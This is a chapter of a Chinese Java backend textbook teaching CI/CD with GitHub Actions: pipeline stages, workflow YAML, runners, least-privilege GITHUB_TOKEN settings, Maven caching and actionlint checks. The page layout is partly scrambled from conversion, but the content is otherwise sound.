在 feature 分支上小步提交，推送并发起 PR

push / pull\_request

**CI：构建与测试**

编译、代码规范、单元测试、集成测试、覆盖率与静态检查

检查通过 + 评审通过，合并到 main

**CI：打包制品**

构建 Docker 镜像，打上提交 SHA 标签，推送到镜像仓库

自动部署

**预发布环境 staging**

与生产相同的方式运行同一个镜像，做最后验证

持续交付：人工批准 ／ 持续部署：自动

**生产环境 production**

部署脚本拉取镜像、重启服务、健康检查，失败自动回滚

这张图就是本章要搭建的完整链路。MiniMall 的选择是**持续交付**：合并到 `main` 自动构建镜像，部署到生产 前需要人工批准（53.11 节）。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.1.4 什么时候不需要“全套” CI/CD SHOULD KNOW

**开发者思维** **没有测试的 CI，只是“自动编译”** CI 的价值来自测试。一个项目如果没有一个有意义的自动化测试，CI 能告诉你的只有“它能编译”，远 远不够让人放心地合并和发布。所以顺序应该是：先像第 48–49 章那样写出可靠的测试，再把它们放进 CI；而不是先搭一个漂亮的流水线，里面只有 `mvn compile` 。

同理，**持续部署不是越早越好**。自动上线的前提是：测试覆盖了关键路径、上线后有监控能马上发现异 常（第 54 章）、出了问题能自动或一键回滚（第 52 章）。这三点没有做到时，持续交付加人工审批更 安全。另外，一次性的脚本、只有自己用的练习仓库，不需要配置部署流水线；但哪怕是练习项目，一 个“每次推送都跑测试”的工作流也只需要二十几行 YAML，非常值得。

还要澄清一个常见误解：**CI 不能代替 Code Review**。CI 回答“代码能不能编译、测试是否通过、是否符合 机器能检查的规范”，Code Review 回答“设计是否合理、需求理解是否正确、有没有更简单的写法”（第 17、55 章）。两者在 PR 上同时生效，53.9 节会用分支保护把它们都变成合并的必要条件。

### 53.2 流水线的阶段：Build → Test → Package → Scan → Deploy

**MUST KNOW**

### 53.2.1 五个阶段各做什么 MUST KNOW

**流水线（Pipeline）** 是把代码从提交变成线上服务的一系列自动化阶段。不同团队的叫法略有差异，但都可 以归纳为五段：

| **阶段** | **做什么** | **MiniMall 中用到的工具** | **产物** |
| --- | --- | --- | --- |
| Build 构建 | 拉取代码、准备 JDK、检查代码规范、编译 | checkout、setup-java、Checkstyle、javac | `.class` 文件 |
| Test 测试 | 运行单元测试、切片测试、集成测试，统计覆盖率 | JUnit 5、Mockito、MySQL 服务容器、JaCoCo | 测试报告、覆盖率报告 |
| Package 打包 | 把通过测试的代码打成可部署的制品 | spring-boot-maven-plugin、Docker | JAR、Docker 镜像 |
| Scan 扫描 | 静态分析代码缺陷，检查依赖与镜像漏洞 | SpotBugs、Dependabot（可选镜像扫描） | 缺陷报告、升级PR |
| Deploy 部署 | 把制品部署到目标环境并确认健康 | SSH、deploy.sh、Environment 审批 | 运行中的新版本 |

前四段在 Maven 里几乎可以一条命令完成：第 18 章讲过， `mvn verify` 会依次经过 validate、compile、 test、package、verify 阶段，只要把 Checkstyle 绑定到 validate、把 JaCoCo 与 SpotBugs 的检查绑定到 verify（53.10 节）， `mvn -B verify` 就同时完成了构建、测试、打包与代码扫描。Docker 镜像与部署则由 工作流中单独的 job 完成。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.2.2 失败即停止：为什么阶段是串联的 MUST KNOW

Deploy 通过

Scan staging 到 production 通过

静态分析与依赖 Package

通过 JAR 与镜像

Test 失败 通过

| 单元与集成测试Build |  | 失败 |  |
| --- | --- | --- | --- |
| 规范检查与编译 |  |  | 停止流水线 |
|  | 失败 |  | 标记提交为失败并通知作者 |

失败

图中每一段只有在前一段通过后才执行，任何一段失败，整条流水线立即停止，这条提交被标记为失败。这样 设计有三个理由：

1. **坏的代码不能产出制品**。如果测试失败的提交也能构建镜像，迟早有人把它部署上线。制品只能来自全部 检查都通过的提交。
2. **节省时间与资源**。一个拼写错误让编译失败，就没有必要再花三分钟跑集成测试、再花五分钟构建镜像。
3. **失败原因清晰**。流水线停在哪一段，问题就在哪一段，作者打开日志就知道该看什么。 由此得到一条排列原则：**越便宜、越快、越容易失败的检查放得越靠前**。代码规范检查几秒钟就能完成，放在 最前面；单元测试一两分钟，其次；需要启动数据库的集成测试再其次；镜像构建与部署最慢，放在最后。这 与第 49 章的测试金字塔相呼应：数量最多、速度最快的单元测试在每个 PR 上都完整运行，较慢的集成测试 紧随其后，耗时很长的端到端测试可以在合并后或每晚定时运行，不阻塞每一个 PR。

**最佳实践** **构建一次，到处部署（Build once, deploy many）** 同一次提交只构建一次镜像，然后把**同一个镜像**依次部署到 staging 和 production，不要为每个环境重 新构建。镜像是不可变的，生产上运行的就是 staging 上验证过的那个比特级相同的制品；各环境的差 异（数据库地址、密钥）通过环境变量和配置注入（第 52 章）。如果为生产单独再构建一次，依赖可 能在两次构建之间发布了新版本，staging 的验证就白做了。

**开发者思维** **为什么 Checkstyle 在编译前运行，SpotBugs 却在打包后运行？** 两者检查的对象不同。Checkstyle 读的是**源代码文本**（缩进、命名、导入、大括号），不需要编译，所 以绑定到最早的 validate 阶段，几秒钟就能让“少了大括号”这种问题失败。SpotBugs 分析的是**编译** **后的字节码**，需要先有 `.class` 文件，它能发现空指针路径、 `new BigDecimal(0.1)` 这类源码规范检查 发现不了的缺陷，但也更慢，所以放在 verify 阶段。工具的位置由“它需要什么输入”和“它有多快” 共同决定。

| **53.3 GitHub Actions 核心概念**  | **MUST KNOW** |  |
| --- | --- | --- |
| **53.3.1 九个核心概念 MUST KNOW** | **53.3.1 九个核心概念 MUST KNOW** | **53.3.1 九个核心概念 MUST KNOW** |
| **GitHub Actions** 是 GitHub 内置的 CI/CD 平台：你在仓库的  |  | `.github/workflows/` 目录中用 YAML 文件描 |

述“发生什么事情时、在什么机器上、按什么步骤做什么”，GitHub 负责调度机器、执行步骤、记录日志，

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 并把结果显示在提交和 PR 上。它的配置和代码放在同一个仓库里，随代码一起评审、一起留下版本历史，这 种做法叫做流水线即代码（Pipeline as Code）。

| **概念** | **是什么** | **本章中的例子** |
| --- | --- | --- |
| Workflow 工作流 | `.github/workflows/` 中的一个 YAML 文件，描述一个完整的自动化流程 | `ci.yml` 、 `deploy.yml` |
| Event 事件 | 触发工作流的事情，写在 `on:` 下 | `push` 、 `pull_request` 、`workflow_dispatch` |
| Job 任务 | 在同一台 runner 上执行的一组步骤；多个 job 默认并行 | `build` 、 `integration-test` 、 `docker` |
| Step 步骤 | job 中按顺序执行的一项操作： `run` 一段命令，或 `uses` 一个 action | `run: mvn -B verify` |
| Runner 运行器 | 执行 job 的机器 | GitHub 托管的 `ubuntu-latest` |
| Action 动作 | 可复用的步骤，别人写好、你直接调用 | `actions/checkout@v4` |
| Secret 机密 | 加密保存的敏感配置，日志中自动打码 | `DEPLOY_SSH_KEY` 、 `GITHUB_TOKEN` |
| Artifact 制品 | job 产生、上传到 GitHub 保存的文件 | 测试报告、覆盖率报告 |
| Environment 环境 | 部署目标，可以配置审批人与专属 Secrets | `staging` 、 `production` |

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.3.2 它们是怎样组合在一起的 MUST KNOW

Event push 或 pull\_request

Workflow .github/workflows/ci.yml

Job build Job integration-test Job docker runs-on: ubuntu-latest needs: build needs: build, integration-test

Step 1：checkout 拉取代码 GHCR 镜像仓库

Step 2：setup-java 安装 JDK 21

Step 3：run mvn -B verify

Step 4：upload-artifact 上传 报告

Artifact：reports

读这张图要抓住三个关系：

- **事件触发工作流**。一个仓库可以有多个工作流文件，每个文件用 `on:` 声明自己关心哪些事件；一次 `push`

可能同时触发好几个工作流。

- **工作流包含多个 job，job 之间默认并行**。 `needs` 把它们串成有先后顺序的依赖图： `integration-test`

等 `build` 成功后才开始， `docker` 等前两者都成功后才开始。前面的 job 失败，依赖它的 job 会被跳过。

- **job 包含多个 step，step 严格按顺序执行**。同一个 job 的所有 step 运行在同一台机器上，共享文件系 统：第 1 步拉下来的代码，第 3 步可以直接编译。任何一个 step 失败（命令以非零退出码结束），后面 的 step 默认都不再执行。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.3.3 Runner：每个 job 都在一台全新的机器上 MUST KNOW

**GitHub 托管的 runner（GitHub-hosted runner）** 是 GitHub 为每个 job 临时分配的一台虚拟机，job 结 束就销毁。 `runs-on: ubuntu-latest` 表示使用 GitHub 当前最新的 Ubuntu LTS 镜像，上面预装了 Git、 Docker、多个版本的 JDK、Maven、MySQL 客户端等常用软件（完整清单见 GitHub 的 `actions/runner-` `images` 仓库）。这个设计带来几个直接后果：

1. **job 之间不共享文件**。 `build` 编译出的 `target/` 目录， `docker` job 里看不到，每个 job 都要重新 `checkout` 。需要在 job 之间传递文件时，用 Artifact 上传下载（53.7 节）；需要跨多次运行复用的依赖 下载，用缓存（53.5 节）。
2. **环境永远是干净的**。没有残留的 `target/` ，没有你本地 `~/.m2` 里手工装过的 JAR，也没有你电脑上的环 境变量。这正是 CI 能发现“在我电脑上能跑”问题的原因。
3. **环境和你的电脑不同**。托管 runner 的时区是 UTC，文件系统区分大小写，换行符是 LF，同一目录下文件 的遍历顺序也和 Windows 不同。53.6 节的调试训练会遇到由此引起的“本地通过、CI 失败”。

另一种是**自托管 runner（self-hosted runner）**：在你自己的服务器上安装 runner 程序，让它领取 job。 适用于需要特殊硬件、需要访问公司内网、或者构建量很大想节省费用的场景。代价是机器的安全、清理与升 级都要自己负责。GitHub 官方建议不要在公开仓库上使用自托管 runner：任何人提交一个 PR，都可能让你 的机器执行他写的代码。公开仓库使用标准的托管 runner 免费，私有仓库按套餐有每月的免费分钟数（以官 方计费文档为准）。

**深入原理** **一次工作流运行的完整过程**

1. 你推送提交后，GitHub 找出这个提交里 `.github/workflows/` 下所有工作流文件，检查哪些文件的 `on:` 匹配这个事件。**用的是被触发那次提交中的工作流文件版本**，所以在 PR 里修改 `ci.yml` ，这个 PR 自己的检查就按修改后的版本运行。
2. 匹配的工作流生成一次**运行（run）**，其中没有依赖的 job 立即进入队列，有 `needs` 的 job 等待前 置 job。
3. 空闲的 runner 领取 job。job 开始时，GitHub 为它签发一个只在本 job 内有效的临时令牌 `GITHUB_TOKEN` ，job 结束即失效。
4. runner 下载这个 job 用到的 action，然后逐个执行 step。**每个** `run` **都是一个新的 Shell 进程**：上 一步 `cd` 进的目录、 `export` 的变量，下一步都没有了。要把值传给后续步骤，需要写入 runner 提 供的特殊文件，例如 `echo "NAME=value" >> "$GITHUB_ENV"` 。
5. 所有 step 执行完，再执行各个 action 注册的收尾步骤（例如 setup-java 保存依赖缓存），然后把 job 的结论作为**检查（check）** 报告给对应的提交，PR 页面的检查列表就来自这里。最后虚拟机被 销毁。

还有一个和 Shell 有关的细节：Linux 上没有写 `shell:` 的 `run` ，实际执行的是 `bash -e {0}` ，只有 - `e` （任何命令失败就退出），**没有** `-o pipefail` ；显式写 `shell: bash` 时执行的才是 `bash --noprofile` `--norc -eo pipefail {0}` 。区别在管道命令上。笔者用 `false` 模拟一条失败的 `mvn` 命令：

**Shell** `# pipe-demo.sh`_：用_`  false  `_模拟一条失败的_`  mvn  `_命令_

```
false | tee build.logecho "step finished"
```

运行结果：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

$ bash -e pipe-demo.sh; echo "exit=$?" step finished

exit=0 $ bash --noprofile --norc -eo pipefail pipe-demo.sh; echo "exit=$?"

exit=1

### 没有 pipefail 时，管道的退出码取最后一个命令（ tee ，成功），失败被吞掉了，步骤显示为绿色。

### 所以写 mvn -B verify \| tee build.log 这类管道命令时，一定要给 step 加上 shell: bash ，或在工 作流顶层用 defaults.run.shell: bash 统一设置。

### 53.4 第一个 Workflow：提交即测试 MUST KNOW

## 53.4.1 准备：一个有测试的 Maven 工程 MUST KNOW

### 工作流只是“替你执行命令的机器人”，它能验证什么，取决于工程里有什么测试。配套工程的结构如下：

ch53-github-actions/ ├── .github/workflows/ci.yml 最终版 CI（本章逐步写成）

├── .github/workflows/deploy.yml 手动部署（53.8 节） ├── examples/workflows/ 分步讲解用的工作流，不会被 GitHub 触发

├── config/ Checkstyle 与 SpotBugs 的规则（53.10 节） ├── pom.xml

└── src/ ├── main/java/com/example/minimall/ controller、service、mapper、entity……

 └── test/java/com/example/minimall/ 25 个单元/切片测试 + 3 个集成测试

### 测试覆盖了 MiniMall 中最适合自动验证的几类逻辑： PriceCalculatorTest 用参数化测试检查满减、折扣与

四舍五入的边界（第 48 章）； OrderStatusTest 检查订单状态转换； OrderNoGeneratorTest 注入固定的 Clock 检查 23 位订单号； ProductServiceTest 用 Mockito 隔离 Mapper； ProductControllerTest 用 @WebMvcTest 与 @MockitoBean 检查 200 与 404 的响应体（第 49 章）。另有两个带 @Tag("integration") 的测试类（共 3 个测试）需要真实的 MySQL，53.6 节再处理它们。

## 53.4.2 编写 .github/workflows/ci.yml MUST KNOW

### 在仓库根目录创建 .github/workflows/ci.yml （配套工程中这一版保存在 examples/workflows/01-first-

### ci.yml ）：

**.github/workflows/ci.yml** **YAML**

_# 第一个工作流（53.4 节）：每次推送到 main、每个指向 main 的 PR，都执行一次 mvn -B verify_ name: CI

on: push:

 branches: \[main\] pull\_request:

 branches: \[main\]

permissions: contents: read

jobs: build:

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 runs-on: ubuntu-latest steps:

 - name: Check out code uses: actions/checkout@v4

 - name: Set up JDK 21 uses: actions/setup-java@v4

 with: distribution: temurin

 java-version: '21' cache: maven

 - name: Build and test run: mvn -B verify

### 二十几行 YAML 表达的意思是：当有人向 main 推送提交，或者发起、更新一个目标为 main 的 PR 时，在 一台全新的 Ubuntu 虚拟机上拉取代码、安装 Temurin JDK 21（并启用 Maven 依赖缓存），然后执行 mvn -B verify ；命令失败，这次运行就失败。53.5 节逐行解释每个关键字。

## 53.4.3 推送之前：在本机运行同一条命令 MUST KNOW

CI 执行的就是一条普通的 Maven 命令，所以推送之前先在本机执行同一条命令，是减少 CI 失败最便宜的办 法。配套工程的 pom.xml 已经加入了 53.10 节的质量门禁，你自己的项目还没有这些插件时，输出中不会出 现 Checkstyle、JaCoCo、SpotBugs 这几段。笔者在 JDK 21.0.12 与 Maven 3.9.16 上从干净的状态（没有 target/ ，相当于 CI 中刚 checkout 的代码）执行 mvn -B verify ，运行结果（节选，路径已缩写，省略了 各测试类的明细）：

\[INFO\] --- checkstyle:3.6.0:check (checkstyle) @ minimall --- \[INFO\] Starting audit...

Audit done. \[INFO\] You have 0 Checkstyle violations.

\[INFO\] \[INFO\] --- jacoco:0.8.16:prepare-agent (prepare-agent) @ minimall --- \[INFO\] argLine set to -javaagent:...\\org.jacoco.agent-0.8.16-runtime.jar=destfile=... \[INFO\] --- compiler:3.14.1:compile (default-compile) @ minimall --- \[INFO\] --- surefire:3.5.6:test (default-test) @ minimall --- ...

\[INFO\] Tests run: 25, Failures: 0, Errors: 0, Skipped: 0 \[INFO\] --- jar:3.4.2:jar (default-jar) @ minimall --- \[INFO\] --- spring-boot:3.5.16:repackage (repackage) @ minimall --- \[INFO\] --- jacoco:0.8.16:report (report) @ minimall --- \[INFO\] Analyzed bundle 'minimall' with 14 classes

\[INFO\] --- jacoco:0.8.16:check (check) @ minimall --- \[INFO\] All coverage checks have been met.

\[INFO\] --- spotbugs:4.10.5.0:check (spotbugs) @ minimall --- \[INFO\] BugInstance size is 0

\[INFO\] Error size is 0 \[INFO\] No errors/warnings found

\[INFO\] BUILD SUCCESS \[INFO\] Total time: 58.600 s

### 这段输出就是 53.2 节流水线前四段的缩影：validate 阶段先做规范检查（0 个违规），然后给测试 JVM 挂 上覆盖率探针、编译、运行 25 个测试、打出可执行 JAR，最后在 verify 阶段检查覆盖率阈值与字节码缺陷。 任何一段失败，Maven 都以非零退出码结束，CI 中对应的 step 就会变红。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.4.4 推送之后：在 GitHub 上查看结果 MUST KNOW

开发者 GitHub Runner 虚拟机

git push（或更新 PR）

|  | 匹配 .github/workflows 中各文件的 on 条件分配 job build，签发 GITHUB\_TOKEN |
| --- | --- |
|  | 拉取代码与 action |

安装 JDK，恢复缓存，执行 mvn -B verify

上报每个 step 的日志与 job 结论

提交旁显示通过或失败，PR 页面更新检查状态

以下界面描述依据 GitHub 官方文档，界面文字可能随改版略有变化。推送后打开仓库的 **Actions** 标签页， 左侧是工作流列表（显示 `name:` 的值 `CI` ），右侧是运行记录，状态依次为排队、运行中、成功或失败。点 进一次运行可以看到 job 列表与依赖关系图；再点进 job，每个 step 是一个可折叠的日志块，失败的 step 自动展开。运行页面可以重新运行全部 job 或只重新运行失败的 job，并可勾选启用调试日志。 在 PR 页面，合并按钮上方的检查区域会列出每个 job 的结果，例如 `CI / build (pull_request)` ，全部通过 时显示所有检查已通过，任何一个失败时显示有检查未通过，并提供 Details 链接直接跳到日志。提交列表中 每个提交旁边也有一个状态图标，鼠标悬停可以看到各个检查的结论。

**阶段验收** **你已经拥有了一条最小的 CI**

到这里，“提交即测试”已经成立：任何人推送到 `main` 或更新 PR，25 个测试和规范检查都会在干净 的机器上自动执行。确认自己能回答：这次运行用的是哪一版 `ci.yml` ？（被触发那次提交里的版本）测 试失败时，PR 页面会显示什么？（检查失败，附带日志链接）

### 53.5 逐行读懂 Workflow YAML MUST KNOW

### 53.5.1 文件位置与 YAML 基础 MUST KNOW

工作流文件必须直接放在仓库根目录的 `.github/workflows/` 下，扩展名为 `.yml` 或 `.yaml` ，文件名随意 （ `ci.yml` 、 `build.yaml` 都可以）。放在 `.github/workflow/` （少了 s）、 `.github/workflows/ci/` 子目录或 项目的子模块目录里，GitHub 都不会识别。

YAML 的规则在第 30 章写 `application.yml` 时已经接触过，这里补充工作流中最常用的几点：

- **用空格缩进，不能用 Tab**，同一层级的缩进必须对齐。本章统一用 2 个空格。
- `key: value` 是映射， `- item` 是列表， `[main]` 是列表的行内写法，等价于换行写 `- main` 。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

- \| 开始一个**保留换行**的多行字符串，适合写多行 Shell 脚本或多个路径； `>-` 开始一个**折叠**的多行字符 串，各行用空格连接成一行，适合写很长的一行参数（53.6 节的 `options` ）。
- **版本号加引号**： `java-version: '21'` 。不加引号时 YAML 会把它解析成数字， `21` 碰巧没问题，但 `3.10` 会变成 `3.1` ， `17.0` 会变成 `17` 。养成给版本号加引号的习惯。

### 53.5.2 `name` 与 `on` ：什么时候触发 MUST KNOW

`name: CI` 是工作流在 Actions 页面和检查列表中显示的名字。 `on:` 声明触发事件，这是最容易写错、写错了 又“没有任何报错，只是不运行”的部分：

**YAML**

```
on:
  push:
```

 `branches:` \[`main`\] _# 推送到_`  main  `_时触发（包括_`  PR  `_合并产生的推送）_ `tags:` \[`'v*.*.*'`\] _# 推送_`  v1.2.0  `_这样的标签时触发_

 `paths-ignore:` _# 只改了文档时不触发_ - `'**.md'`

 `pull_request:` `branches:` \[`main`\] _# 注意：这里过滤的是_`  PR  `_的目标分支，不是来源分支_

 `workflow_dispatch:` _# 允许在_`  Actions  `_页面手动点击运行_ `schedule:`

 - `cron:` `'17 18 * * *'` _# 每天_`  UTC 18:17 `_（北京时间次日_`  02:17 `_）运行_

几个要点：

- `push` 下的 `branches` 、 `tags` 过滤推送的目标：只写了 `branches` 而没写 `tags` 时，推送标签不会触发， 反之亦然； `branches` 与 `paths-ignore` 都写了时，两个条件都满足才触发。
- `pull_request` 默认在 PR 被打开、有新提交推送到 PR 分支、被重新打开时触发。它的 `branches` 过滤的 是**目标分支**： `branches: [main]` 表示“合并到 main 的 PR”。
- PR 触发的运行，检出的不是 PR 分支的最新提交，而是 GitHub 预先生成的**合并提交**（ `refs/pull/`编 号`/merge` ），也就是“假如现在合并，main 会变成什么样”。所以 PR 检查验证的是合并后的结果，这 正是 CI 的意义。
- `schedule` 的 cron 表达式默认按 UTC 解释（较新的语法允许在每一条下面加 `timezone:` `'Asia/Shanghai'` 这样的 IANA 时区名），只对默认分支最新提交中的工作流生效，最短间隔 5 分钟；每 个整点前后是平台的高峰，定时运行可能被推迟，所以示例特意避开整点，选在 18:17。
- `paths` 、 `paths-ignore` 很省资源，但和分支保护的必需检查一起使用时有陷阱，53.9 节专门讨论。

### 53.5.3 `permissions` ：只给 `GITHUB_TOKEN` 最小的权限 MUST KNOW

每个 job 开始时，GitHub 自动签发一个临时令牌 `GITHUB_TOKEN` ，action 用它访问本仓库：checkout 用它 拉代码，53.7 节用它推送镜像。它的默认权限取决于仓库设置 Settings → Actions → General → Workflow permissions：可以是“读写”，也可以是“只读”，较新创建的账号和组织通常默认只读。依赖 默认值是不可靠的，所以在工作流里显式声明：

**YAML**

```
permissions:
  contents: read
```

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

规则只有两条，但非常关键：**一旦写了** `permissions` **，没有列出的权限全部变成** `none` ； `write` 包含 `read` 。 `contents: read` 足够 checkout 拉取代码。写在工作流顶层的 `permissions` 作用于所有 job，写在某个 job 里的会**替换**这个 job 的权限。53.7 节的 `docker` job 就会单独声明 `packages: write` ，其他 job 保持只读。

**警告** **不要图省事写** `permissions: write-all` `GITHUB_TOKEN` 能做的事情很多：推送代码、创建 Release、修改 Issue、发布包。工作流里任何一个 step（包括你引用的第三方 action）都能拿到这个令牌。如果某个 action 的新版本被人植入了恶意代 码，它拿到的令牌权限越大，能造成的破坏就越大：改你的代码、删你的 Release。最小权限原则（第 43 章）在 CI 中同样适用：顶层只读，哪个 job 需要写权限，就只给那个 job 加上它需要的那一项。

### 53.5.4 `jobs` 、 `runs-on` 与 `steps` MUST KNOW

**YAML**

`jobs:` `build:` ` # job  `_的_`  ID `_：在_`  needs  `_中引用；以字母或 \_ 开头，只含字母、数字、- 和 \__ `runs-on:` `ubuntu-latest` _# 用哪种_`  runner `

 `steps:` - `name:` `Check` `out` `code` ` # step  `_的显示名，可省略_

 `uses:` `actions/checkout@v4` _# 调用_`  action `_：仓库/名称@版本_

`uses: actions/checkout@v4` 表示使用 GitHub 上 `actions/checkout` 仓库的 `v4` 版本。它把触发本次运行的 那个提交检出到 runner 的工作目录，默认只取这一个提交（ `fetch-depth: 1` ），速度最快；需要完整历史 （例如用 `git describe` 生成版本号）时设置 `fetch-depth: 0` 。

`actions/setup-java@v4` 在 runner 上安装 JDK 并设置 `JAVA_HOME` 与 `PATH` 。 `with:` 下是传给 action 的**输入** **（inputs）**： `distribution: temurin` 选择 Eclipse Temurin 发行版，与全书的基线一致（ `distribution` 是 必填项，没有默认值）； `java-version: '21'` 选择 JDK 21 系列（runner 上已经缓存了符合条件的 21.x 时 直接使用，否则下载；想每次都用最新的补丁版本，再加 `check-latest: true` ）； `cache: maven` 开启 Maven 依赖缓存（53.5.6 节）。

`run: mvn -B verify` 在 Shell 中执行命令。托管 runner 预装了 Maven， `mvn` 会使用上一步安装的 JDK 21。 `-B` 是 `--batch-mode` ，**批处理模式**：Maven 不会等待任何交互输入，也不输出彩色控制字符，日志干 净、适合机器阅读。选 `verify` 而不是 `package` 或 `install` ，是因为覆盖率检查和静态分析绑定在 verify 阶 段， `package` 会跳过它们； `install` 会把 JAR 复制到本地仓库，而 runner 用完即毁，这一步纯属浪费。如 果项目提交了 Maven Wrapper（第 18.13 节），把 `mvn` 换成 `./mvnw` ，CI 就会使用 `.mvn/wrapper/maven-` `wrapper.properties` 锁定的 Maven 版本。

**版本说明** **action 的主版本** 本书按全书版本基线使用 `actions/checkout@v4` 与 `actions/setup-java@v4` 。截至本书写作时（2026 年 11 月），这两个 action 已分别发布到 v7 与 v6， `actions/upload-artifact` 与 docker 系列 action 也都有了更新的主版本。本章用到的输入在新主版本中依然存在，升级前读一下各 action 的 Release Notes 即可；53.10 节配置的 Dependabot 会在新版本发布时自动提交升级 PR。 `@v4` 这种写法引用的 是一个会随 v4 系列的次版本与补丁版本移动的标签，安全要求更高的团队会把第三方 action 固定到完 整的提交 SHA（53.8 节）。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.5.5 表达式、上下文与 `if` MUST KNOW

`${{ }}` 是 GitHub Actions 的**表达式（expression）** 语法，在运行时求值后替换到 YAML 中。表达式里可 以访问各种**上下文（context）**：

| **上下文** | **内容** | **例子** |
| --- | --- | --- |
| `github` | 本次运行的事件与仓库信息 | `github.sha` 、 `github.ref` 、 `github.event_name` 、`github.repository` |
| `secrets` | 加密的 Secrets | `secrets.GITHUB_TOKEN` 、 `secrets.DEPLOY_HOST` |
| `vars` | 非敏感的配置变量 | `vars.APP_URL` |
| `env` | 工作流、job、step 中定义的环境变量 | `env.IMAGE_TAG` |
| `steps` | 本 job 中已执行步骤的结果与输出 | `steps.meta.outputs.tags` |
| `needs` | 依赖的 job 的结果与输出 | `needs.build.result` |
| `inputs` | 手动触发时填写的参数 | `inputs.image-tag` |

`if:` 决定 step 或 job 是否执行，其中的表达式可以省略 `${{ }}` 。几个状态函数决定了“前面失败之后还执 不执行”： `success()` （默认，前面全部成功才执行）、 `failure()` （前面有失败才执行，适合发失败通 知）、 `always()` （无论如何都执行）、 `cancelled()` （运行被取消时）。最终版 `ci.yml` 在测试之后上传报 告：

**YAML**

 - `name:` `Upload` `reports` `if:` `always()` _# 测试失败时最需要看报告，所以无论成败都上传_

```
        uses: actions/upload-artifact@v4        with:
          name: reports          path: |
            target/surefire-reports/            target/site/jacoco/
            target/checkstyle-result.xml            target/spotbugsXml.xml
          retention-days: 7
```

如果没有 `if: always()` ， `mvn -B verify` 一失败，这一步就被跳过，恰恰在最需要报告的时候拿不到报告。 上传后，运行页面底部的 Artifacts 区域可以下载 `reports.zip` 。 `path` 列出多个路径时，upload-artifact 以 它们最近的公共父目录（这里是 `target/` ）作为压缩包的根，所以解压后用浏览器打开 `site/jacoco/index.html` 查看覆盖率。Artifact 默认保存 90 天， `retention-days: 7` 让它一周后自动删除， 节省存储空间。

### 53.5.6 依赖缓存： `cache: maven` 做了什么 SHOULD KNOW

每个 job 都在全新的虚拟机上运行，没有缓存时，每次都要从 Maven 中央仓库重新下载几十兆的依赖。 `setup-java` 的 `cache: maven` 用 GitHub 的缓存服务解决这个问题。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**深入原理** **缓存的键、命中与作用域** `setup-java@v4` 计算一个缓存键： `setup-java-`操作系统` -CPU  `架构`-maven-`所有`  pom.xml  `内容的哈希 （例 如 `setup-java-Linux-x64-maven-` 后接哈希值）。job 开始时用这个键查找缓存，命中就把 `~/.m2/repository` 解压回来；job 结束时，如果开始时没有精确命中，就把当前的 `~/.m2/repository` 打包保存到这个键下。由此推出三个行为：

1. **pom.xml 不变，缓存一直命中**；任何一个 `pom.xml` 改动（哪怕只改了一个版本号），哈希就变 了，第一次运行要重新下载全部依赖，之后又能命中新缓存。setup-java 有意不做“前缀模糊匹 配”，源码注释给出的理由是依赖更新后从干净的缓存开始，避免旧版本 JAR 越积越多。
2. **缓存按分支隔离**。一次运行可以读取当前分支和默认分支（main）的缓存，PR 还能读取目标分支的 缓存。所以 main 上先跑过一次，所有新分支的第一次运行也能命中。
3. **缓存可能被清理**。仓库的缓存总量有上限，超出时按最后访问时间从旧到新淘汰，长期不用的缓存也 会被删除。缓存只是加速手段，**不能依赖它的存在**：没有缓存时构建必须照样成功，只是慢一些。

缓存与 Artifact 容易混淆，它们的用途完全不同：

| **对比项** | **Cache 缓存** | **Artifact 制品** |
| --- | --- | --- |
| 目的 | 加速：跨多次运行复用依赖 | 保存结果：报告、JAR，供人下载或后续 job 使用 |
| 典型内容 | `~/.m2/repository` | `surefire-reports/` 、 `minimall.jar` |
| 丢失的后果 | 只是变慢 | 拿不到结果 |
| 生命周期 | 按访问时间淘汰 | 按保留天数删除（默认 90 天） |

### 53.5.7 提交前用 actionlint 检查工作流 MUST KNOW

工作流写错了，往往要推送之后才知道，有的错误（比如触发条件写错）甚至没有任何报错，工作流只是从此 不再运行。**actionlint** 是一个开源的工作流静态检查工具，能在本地发现语法错误、未知的 action 输入、表 达式错误、引用了不存在的 job 等问题。它是一个单独的可执行文件，从项目的 GitHub Releases 页面下载 对应平台的压缩包即可使用（macOS 也可以用 `brew install actionlint` ）；如果本机装了 shellcheck，它 还会顺带检查 `run:` 中的 Shell 脚本。

用法很简单： `actionlint` 不带参数时检查当前仓库 `.github/workflows/` 下的所有文件，也可以指定文件。 笔者用 actionlint 1.7.12 检查配套工程的全部正式工作流，没有任何输出，退出码为 0，表示没有发现问题。 然后检查一个故意写错的文件 `examples/broken/ci-typos.yml` ：

`examples/broken/ci-typos.yml`**（节选）** **YAML** `on:`

```
  push:
    branch: [main]
...
    runs-on: ubuntu-lastest
...
      - uses: actions/setup-java@v4
        with:
          java-versoin: '21'
          cache: maven...
        run: echo "ref is ${{ github.ref_nam }}"
```

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

... run: echo "commit ${{ github.sha }"

### 运行结果（执行 actionlint -no-color examples/broken/ci-typos.yml ；长行已折行，可选值列表与源码指 示行已省略）：

examples/broken/ci-typos.yml:6:5: unexpected key "branch" for "push" section. expected one of "branches", "branches-ignore", "paths", "paths-ignore", "tags",

 "tags-ignore", "types", "workflows" \[syntax-check\] examples/broken/ci-typos.yml:12:14: label "ubuntu-lastest" is unknown. available

 labels are "windows-latest", ..., "ubuntu-latest", ... \[runner-label\] examples/broken/ci-typos.yml:16:15: missing input "distribution" which is required

 by action "actions/setup-java@v4". all required inputs are "distribution" \[action\] examples/broken/ci-typos.yml:18:11: input "java-versoin" is not defined in action

